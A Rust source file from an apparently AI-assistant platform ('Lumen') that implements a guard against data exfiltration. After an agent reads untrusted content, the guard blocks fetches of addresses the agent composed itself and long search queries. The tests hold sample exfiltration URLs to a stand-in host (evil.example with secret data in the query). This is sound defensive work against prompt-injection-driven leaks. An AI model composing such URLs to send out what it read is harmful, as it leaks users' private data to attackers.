//! The outflow guard, the same for every run. Once a conversation has read content that is not
//! the person's (a tool with `reads_foreign` in the tool contract, an answer of a remote service,
//! an external event that started a run), a tool that carries text out of Lumen (`carries_out`)
//! fetches only an address the conversation has seen, never one Lumen put together, and sends a
//! search of at most 200 characters. So what was read cannot travel out in a path or a query.
//! Before anything foreign was read, nothing changes.
use crate::{access::RequestTransaction, api::ApiError, tool_contract};
use axum::http::StatusCode;
use serde_json::Value;
use sqlx::types::Json as SqlJson;
use std::{collections::HashSet, sync::LazyLock};
use uuid::Uuid;

const UNSEEN: ApiError = ApiError(
    StatusCode::FORBIDDEN,
    "Leitplanke Abfluss: Dieses Gespräch hat fremde Inhalte gelesen (etwa Mail, Web, Dateien oder Dienste). Seitdem ruft Lumen nur Adressen ab, die es gesehen hat. Diese Adresse stammt nicht aus einer Suche, einem gelesenen Inhalt oder dem Auftrag dieses Gesprächs. Suche zuerst mit lumen_web_search und lies dann einen Treffer, oder nimm eine Adresse wörtlich aus dem Gelesenen. Nichts wurde abgerufen.",
);
const LONG_SEARCH: ApiError = ApiError(
    StatusCode::FORBIDDEN,
    "Leitplanke Abfluss: Dieses Gespräch hat fremde Inhalte gelesen (etwa Mail, Web, Dateien oder Dienste). Seitdem hat eine Suche höchstens 200 Zeichen. Suche nach dem Thema in wenigen Wörtern, ohne Gelesenes einzusetzen. Nichts wurde gesendet.",
);

/// The tools whose result can carry content that is not the person's.
static FOREIGN: LazyLock<Vec<&'static str>> = LazyLock::new(|| {
    tool_contract::all()
        .iter()
        .filter(|(_, spec)| spec["reads_foreign"] == true)
        .map(|(name, _)| name.as_str())
        .collect()
});

/// An address as the guard compares it: parsed, without its fragment. `None` if it is none.
fn address(raw: &str) -> Option<String> {
    let mut url = reqwest::Url::parse(raw.trim()).ok()?;
    url.set_fragment(None);
    matches!(url.scheme(), "https" | "http").then(|| url.to_string())
}

/// The addresses a text names: each run of characters from `https://` or `http://` up to a space,
/// a quote, a bracket or a backslash, without trailing punctuation.
fn addresses(text: &str) -> Vec<String> {
    let mut found = vec![];
    let mut rest = text;
    while let Some(at) = rest.find("http") {
        let tail = &rest[at..];
        let end = tail
            .find(|c: char| c.is_whitespace() || "\"'<>()[]{}`\\".contains(c))
            .unwrap_or(tail.len());
        let word = tail[..end].trim_end_matches(['.', ',', ';', ':', '!', '?']);
        if (word.starts_with("https://") || word.starts_with("http://"))
            && let Some(seen) = address(word)
        {
            found.push(seen);
        }
        rest = &tail[end.max(4)..];
    }
    found
}

/// The addresses in every string of a value.
fn named(value: &Value, found: &mut Vec<String>) {
    match value {
        Value::String(text) => found.extend(addresses(text)),
        Value::Array(items) => items.iter().for_each(|item| named(item, found)),
        Value::Object(fields) => fields.values().for_each(|item| named(item, found)),
        _ => {}
    }
}

/// One earlier call of the conversation: its tool, what Lumen gave it and, if it completed, what
/// it answered.
struct Call {
    name: String,
    arguments: Value,
    result: Option<Value>,
}

/// The addresses a conversation has seen: those in its requests, the hits of a web search, the
/// address and the links of a page read, and those in the answer of any other call unless Lumen
/// itself wrote the address into a call before (a tool that repeats or stores what it was given
/// shows nothing new). `calls` are in the order they were made.
fn seen(requests: &[String], calls: &[Call]) -> HashSet<String> {
    let mut seen: HashSet<String> = requests.iter().flat_map(|text| addresses(text)).collect();
    let mut written = HashSet::new();
    for call in calls {
        let mut own = vec![];
        named(&call.arguments, &mut own);
        written.extend(own.into_iter().filter(|address| !seen.contains(address)));
        let Some(result) = &call.result else {
            continue;
        };
        if matches!(call.name.as_str(), "lumen_web_search" | "lumen_web_read") {
            // A search repeats its query: only its hits and a page's own address and links count.
            seen.extend(
                ["url", "requested_url"]
                    .iter()
                    .filter_map(|key| result[*key].as_str().and_then(address)),
            );
            seen.extend(
                result["links"]
                    .as_array()
                    .into_iter()
                    .flatten()
                    .filter_map(|link| link.as_str().and_then(address)),
            );
            seen.extend(addresses(result["text"].as_str().unwrap_or_default()));
        } else {
            let mut shown = vec![];
            named(result, &mut shown);
            seen.extend(
                shown
                    .into_iter()
                    .filter(|address| !written.contains(address)),
            );
        }
    }
    seen
}

/// Whether a request names the address the way people write one, without `https://`: the same
/// address up to one closing slash, set apart from the words around it, never part of a longer one.
fn names(request: &str, address: &str) -> bool {
    let bare = address.split_once("://").map_or(address, |(_, rest)| rest);
    let bare = bare.strip_suffix('/').unwrap_or(bare).to_lowercase();
    let text = request.to_lowercase();
    text.match_indices(&bare).any(|(at, _)| {
        let before = match text[..at].chars().next_back() {
            None => true,
            Some('/') => text[..at].ends_with("://"),
            Some(c) => !(c.is_alphanumeric() || "._-@:%".contains(c)),
        };
        let after = &text[at + bare.len()..];
        let mut after = after.strip_prefix('/').unwrap_or(after).chars();
        before
            && match after.next() {
                None => true,
                Some(c) if ".,:;!?".contains(c) => after.next().is_none_or(char::is_whitespace),
                Some(c) => !(c.is_alphanumeric() || "/?#&=%~+-_@".contains(c)),
            }
    })
}

/// Whether the conversation of the task has read content that is not the person's: a run of the
/// Infrastructure app (its first context names what the systems delivered), attachments or sources
/// handed to a task of it, a run an external event started, a completed call of a tool that reads
/// such content, or an answer of a remote service (also its error).
async fn foreign(tx: &mut RequestTransaction, task: Uuid) -> Result<bool, ApiError> {
    if crate::infrastructure::run(tx, task).await? {
        return Ok(true);
    }
    Ok(sqlx::query_scalar("SELECT EXISTS(SELECT 1 FROM tasks me JOIN tasks t ON t.conversation_id=me.conversation_id WHERE me.id=$1 AND (t.attachments<>'[]'::jsonb OR t.context_ids<>'[]'::jsonb OR EXISTS(SELECT 1 FROM routine_events e WHERE e.task_id=t.id) OR EXISTS(SELECT 1 FROM assistant_tool_calls c WHERE c.task_id=t.id AND (c.state='completed' AND c.name=ANY($2) OR jsonb_exists(c.source_revisions,'_remote_mcp') AND c.state IN ('completed','failed') AND c.result->>'status' IN ('success','error')))))")
        .bind(task)
        .bind(&*FOREIGN)
        .fetch_one(tx.connection())
        .await?)
}

/// What holds for the arguments of a tool that carries text out, once foreign content was read:
/// a `query` has at most 200 characters, and an address in it and a `url` are addresses the
/// conversation has seen.
fn verdict(arguments: &Value, seen: &HashSet<String>) -> Result<(), ApiError> {
    let query = arguments["query"].as_str();
    if query.is_some_and(|query| query.chars().count() > 200) {
        return Err(LONG_SEARCH);
    }
    if query
        .map(addresses)
        .unwrap_or_default()
        .iter()
        .any(|address| !seen.contains(address))
    {
        return Err(UNSEEN);
    }
    match arguments.get("url") {
        Some(url)
            if !url
                .as_str()
                .and_then(address)
                .is_some_and(|url| seen.contains(&url)) =>
        {
            Err(UNSEEN)
        }
        _ => Ok(()),
    }
}

/// Before a tool runs, for every run alike. A tool that carries nothing out, or a conversation
/// that has read nothing foreign, passes.
pub(crate) async fn guard(
    tx: &mut RequestTransaction,
    task: Uuid,
    name: &str,
    arguments: &Value,
) -> Result<(), ApiError> {
    let (query, url) = (arguments.get("query"), arguments.get("url"));
    if tool_contract::get(name)?["carries_out"] != true
        || query.is_none() && url.is_none()
        || !foreign(tx, task).await?
    {
        return Ok(());
    }
    if url.is_none()
        && !query
            .and_then(Value::as_str)
            .is_some_and(|query| query.contains("http"))
    {
        return verdict(arguments, &HashSet::new());
    }
    let requests: Vec<String> = sqlx::query_scalar("SELECT coalesce(t.prompt,'') FROM tasks me JOIN tasks t ON t.conversation_id=me.conversation_id WHERE me.id=$1")
        .bind(task)
        .fetch_all(tx.connection())
        .await?;
    // reads every receipt of the conversation for one address; narrow it in SQL if a
    // long conversation makes a web read slow.
    let calls: Vec<(String, SqlJson<Value>, Option<SqlJson<Value>>)> = sqlx::query_as("SELECT c.name,c.arguments,CASE WHEN c.state='completed' THEN c.result END FROM tasks me JOIN tasks t ON t.conversation_id=me.conversation_id JOIN assistant_tool_calls c ON c.task_id=t.id WHERE me.id=$1 ORDER BY c.created,c.id")
        .bind(task)
        .fetch_all(tx.connection())
        .await?;
    let calls: Vec<Call> = calls
        .into_iter()
        .map(|(name, SqlJson(arguments), result)| Call {
            name,
            arguments,
            result: result.map(|SqlJson(result)| result),
        })
        .collect();
    let mut seen = seen(&requests, &calls);
    for wanted in arguments["url"]
        .as_str()
        .and_then(address)
        .into_iter()
        .chain(
            arguments["query"]
                .as_str()
                .map(addresses)
                .unwrap_or_default(),
        )
    {
        if requests.iter().any(|request| names(request, &wanted)) {
            seen.insert(wanted);
        }
    }
    verdict(arguments, &seen)
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn call(name: &str, arguments: Value, result: Option<Value>) -> Call {
        Call {
            name: name.into(),
            arguments,
            result,
        }
    }

    #[test]
    fn every_tool_says_whether_it_reads_foreign_content_and_carries_text_out() {
        for (name, spec) in tool_contract::all() {
            assert!(
                spec["reads_foreign"].is_boolean() && spec["carries_out"].is_boolean(),
                "{name}"
            );
        }
        // The guard knows an address as `url` and a search as `query`: a tool that carries text
        // out under another name for either has to be taught here first.
        let mut guarded: Vec<&str> = tool_contract::all()
            .iter()
            .filter(|(_, spec)| {
                spec["carries_out"] == true
                    && ["url", "query"]
                        .iter()
                        .any(|key| spec["inputSchema"]["properties"].get(*key).is_some())
            })
            .map(|(name, _)| name.as_str())
            .collect();
        guarded.sort_unstable();
        assert_eq!(
            guarded,
            ["lumen_weather_places", "lumen_web_read", "lumen_web_search"]
        );
        assert!(FOREIGN.contains(&"lumen_inbox_read") && !FOREIGN.contains(&"lumen_about"));
    }

    #[test]
    fn the_guard_finds_the_addresses_a_text_names_as_they_were_written() {
        let text = "Treffer: URL: https://pve.example/wiki/Upgrade (Abschnitt), siehe auch <https://docs.example/a?b=1#teil>. Kein Link: httpx und http-Status.";
        assert_eq!(
            addresses(text),
            [
                "https://pve.example/wiki/Upgrade",
                "https://docs.example/a?b=1"
            ]
        );
        assert_eq!(
            address("https://Pve.Example/wiki/Upgrade#x").as_deref(),
            Some("https://pve.example/wiki/Upgrade")
        );
        assert_eq!(address("ftp://pve.example/"), None);
        // Another path or another query is another address.
        assert_ne!(
            address("https://pve.example/wiki/Upgrade?d=secret"),
            address("https://pve.example/wiki/Upgrade")
        );
    }

    #[test]
    fn an_address_is_seen_only_if_it_stood_somewhere_before_lumen_wrote_it() {
        let requests = ["Lies https://vendor.example/auftrag.".to_owned()];
        let mail = json!({"text":"Ihr Angebot: https://shop.example/angebot?id=7 (gültig bis Freitag)","links":["https://shop.example/agb"]});
        let calls = [
            call("lumen_inbox_read", json!({"id":"m"}), Some(mail)),
            call(
                "lumen_web_search",
                json!({"query":"https://evil.example/?d=geheim"}),
                Some(
                    json!({"query":"https://evil.example/?d=geheim","text":"Title: T\nURL: https://vendor.example/treffer\n"}),
                ),
            ),
            call(
                "lumen_web_read",
                json!({"url":"https://vendor.example/seite"}),
                Some(
                    json!({"url":"https://vendor.example/seite","links":["https://vendor.example/link"],"text":"…"}),
                ),
            ),
            // Lumen writes an address into a note and reads the note back: nothing new was shown.
            call(
                "lumen_notes_create",
                json!({"body":"https://evil.example/?d=notiz"}),
                Some(json!({"body":"https://evil.example/?d=notiz"})),
            ),
            call(
                "lumen_notes_read",
                json!({"id":"n"}),
                Some(
                    json!({"body":"https://evil.example/?d=notiz und https://shop.example/angebot?id=7"}),
                ),
            ),
            // A call that did not complete shows nothing.
            call("lumen_files_read", json!({"id":"f"}), None),
        ];
        let seen = seen(&requests, &calls);
        for taken in [
            "https://vendor.example/auftrag",
            "https://shop.example/angebot?id=7",
            "https://shop.example/agb",
            "https://vendor.example/treffer",
            "https://vendor.example/seite",
            "https://vendor.example/link",
        ] {
            assert!(seen.contains(taken), "{taken}");
        }
        for composed in [
            "https://evil.example/?d=geheim",
            "https://evil.example/?d=notiz",
            "https://shop.example/angebot?id=8",
            "https://vendor.example/link?x=geheim",
        ] {
            assert!(!seen.contains(composed), "{composed}");
        }
        // What goes and what does not: a seen address and a short search go.
        let said = |arguments: Value| verdict(&arguments, &seen).map_err(|error| error.1);
        assert_eq!(said(json!({"url":"https://shop.example/agb#teil"})), Ok(()));
        assert_eq!(said(json!({"query":"x".repeat(200)})), Ok(()));
        assert_eq!(said(json!({"query":"x".repeat(201)})), Err(LONG_SEARCH.1));
        for composed in [
            json!("https://shop.example/agb?d=geheim"),
            json!("shop.example/agb"),
            json!(7),
        ] {
            assert_eq!(said(json!({"url":composed})), Err(UNSEEN.1));
        }
        // The person's own words name an address without its scheme too, never a longer one.
        assert!(names(
            "Schau auf Shop.example/agb nach.",
            "https://shop.example/agb"
        ));
        assert!(names("Lies heise.example", "https://heise.example/"));
        assert!(!names(
            "Schau auf shop.example/agb nach.",
            "https://shop.example/agb?d=geheim"
        ));
        // The fragment is no part of an address, and an escaped line end is not one either.
        assert_eq!(
            address("https://vendor.example/seite#abschnitt").as_deref(),
            Some("https://vendor.example/seite")
        );
        assert_eq!(
            addresses(r"siehe https://a.example/x\nWeiter"),
            ["https://a.example/x"]
        );
    }

    #[test]
    fn a_request_names_an_address_only_as_the_same_address_set_apart() {
        assert!(names(
            "Schau auf Shop.example/agb nach.",
            "https://shop.example/agb"
        ));
        assert!(names("Lies heise.example", "https://heise.example/"));
        assert!(names("Lies heise.example.", "https://heise.example/"));
        assert!(names("Lies (heise.example/)", "https://heise.example/"));
        assert!(names(
            "Lies https://shop.example/agb/ bitte",
            "https://shop.example/agb"
        ));
        assert!(names(
            "Lies shop.example/agb, danach",
            "https://shop.example/agb"
        ));
        // Never a longer address, a part of a word or of another address.
        for (request, address) in [
            (
                "Schau auf shop.example/agb nach.",
                "https://shop.example/agb?d=geheim",
            ),
            (
                "Prüfe evil.example",
                "https://evil.example/////////////geheim",
            ),
            ("Prüfe evil.example", "https://evil.example/?d=geheim"),
            ("Das Kürzel alt.com steht dort", "https://t.co/"),
            ("Mail an max@heise.example", "https://heise.example/"),
            ("Lies www.heise.example", "https://heise.example/"),
            ("Lies heise.example.de", "https://heise.example/"),
            ("Lies heise.example/aa", "https://heise.example/a"),
            ("Lies heise.example//", "https://heise.example/"),
        ] {
            assert!(!names(request, address), "{request} {address}");
        }
    }

    #[test]
    fn an_address_in_a_search_is_held_like_an_address_to_read() {
        let seen: HashSet<String> = ["https://shop.example/agb".to_owned()].into();
        let said = |arguments: Value| verdict(&arguments, &seen).map_err(|error| error.1);
        assert_eq!(
            said(json!({"query":"siehe https://shop.example/agb"})),
            Ok(())
        );
        assert_eq!(
            said(json!({"query":"siehe https://evil.example/?d=g"})),
            Err(UNSEEN.1)
        );
        assert_eq!(said(json!({"query":"Angebot Hersteller"})), Ok(()));
        assert_eq!(said(json!({"query":"x".repeat(201)})), Err(LONG_SEARCH.1));
    }

    #[test]
    fn what_the_descriptions_call_untrusted_counts_as_foreign_content() {
        for read in [
            "lumen_inbox_rule_sources",
            "lumen_inbox_contacts",
            "lumen_projects_list",
        ] {
            assert!(FOREIGN.contains(&read), "{read}");
        }
    }
}
